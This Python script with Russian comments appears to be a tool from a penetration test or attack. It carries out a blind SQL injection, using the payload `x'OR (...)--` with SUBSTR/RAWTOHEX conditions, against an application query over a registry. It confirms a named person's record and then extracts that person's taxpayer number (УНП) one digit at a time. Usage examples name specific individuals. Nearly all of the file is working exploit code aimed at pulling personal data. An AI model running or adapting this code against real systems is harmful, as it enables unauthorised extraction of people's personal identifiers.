"""Извлечение УНП субъекта по ФИО слепым каналом (F-14).

Запрос приложения: `WHERE FULL_NAME = :fio AND UNP = '<значение>'`.
Из-за приоритета операций ветка `OR` выходит за скобку с ФИО, поэтому условие
`SUBSTR(RAWTOHEX(FULL_NAME),1,N)='<hex>'` проверяется по всему реестру.
Цифры УНП определяются по одной пробе на цифру: условие добавляет
префикс `SUBSTR(UNP,1,k)='<префикс>'`.

    python3 tools/grp/name_unp.py "Логойко" "Антон"
    python3 tools/grp/name_unp.py "Логойко" "Антон" --full "Юрьевич"
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402

LIMIT = 99


def hex_cp1251(text):
    return text.encode('cp1251', 'replace').hex().upper()


def probe(cond, encoding='utf-8', timeout=120):
    ok, n, elapsed = raw_condition(cond, timeout=timeout, encoding=encoding)
    return ok, elapsed


def fit(cond):
    return len(cond.encode('utf-8')) <= LIMIT


def name_variants(surname, first=''):
    """Варианты условия поиска по имени: от самого короткого к самому точному."""
    out = []
    if first:
        lit = ('%s %s' % (surname, first)).encode('cp1251')
        out.append(('литерал cp1251: фамилия+имя',
                    "SUBSTR(FULL_NAME,1,%d)='%s'" % (len(lit), lit.decode('cp1251')),
                    'cp1251'))
    out.append(('hex: фамилия',
                "SUBSTR(RAWTOHEX(FULL_NAME),1,%d)='%s'"
                % (len(surname) * 2, hex_cp1251(surname)), 'utf-8'))
    if first:
        part = ('%s %s' % (surname, first)).encode('cp1251')
        out.append(('hex: фамилия+имя',
                    "SUBSTR(RAWTOHEX(FULL_NAME),1,%d)='%s'"
                    % (len(part) * 2, hex_cp1251('%s %s' % (surname, first))), 'utf-8'))
    return out


def digit_probe(name_cond, encoding, prefix, k, digit, timeout=120):
    cond = "%s AND SUBSTR(UNP,1,%d)='%s'" % (name_cond, k, prefix + digit)
    if not fit("x'OR (%s)--" % cond):
        return None, 0
    return probe(cond, encoding=encoding, timeout=timeout)


def extract(name_cond, encoding, t0):
    """Цифры УНП по одной пробе на цифру; возвращает список префиксов."""
    prefixes = ['']
    for k in range(1, 10):
        nxt = []
        for prefix in prefixes:
            for digit in '0123456789':
                ok, elapsed = digit_probe(name_cond, encoding, prefix, k, digit)
                if ok:
                    nxt.append(prefix + digit)
                    print('  UNP[1..%d] = %s%s  (%.1f с)'
                          % (k, prefix, digit, elapsed), flush=True)
        if not nxt:
            print('  на позиции %d совпадений нет' % k, flush=True)
            return []
        prefixes = nxt
        print('  шаг %d: кандидаты %s  [%.0f с]' % (k, prefixes, time.time() - t0),
              flush=True)
    return prefixes


def main():
    surname = sys.argv[1]
    first = sys.argv[2] if len(sys.argv) > 2 and not sys.argv[2].startswith('--') else ''
    t0 = time.time()

    variants = name_variants(surname, first)
    chosen = None
    for label, cond, encoding in variants:
        if not fit("x'OR (%s)--" % cond):
            print('вариант «%s» не влезает' % label)
            continue
        ok, elapsed = probe(cond, encoding=encoding)
        print('вариант «%s»: %s (%.1f с)' % (label, 'есть' if ok else 'нет', elapsed),
              flush=True)
        if ok and chosen is None:
            chosen = (label, cond, encoding)
        if ok and 'имя' in label:
            break

    if not chosen:
        print('имя в реестре не найдено')
        return

    label, cond, encoding = chosen
    print('работаем с вариантом «%s»' % label, flush=True)
    prefixes = extract(cond, encoding, t0)
    print('кандидаты УНП: %s' % prefixes)
    print('всего %.0f с' % (time.time() - t0))


if __name__ == '__main__':
    main()
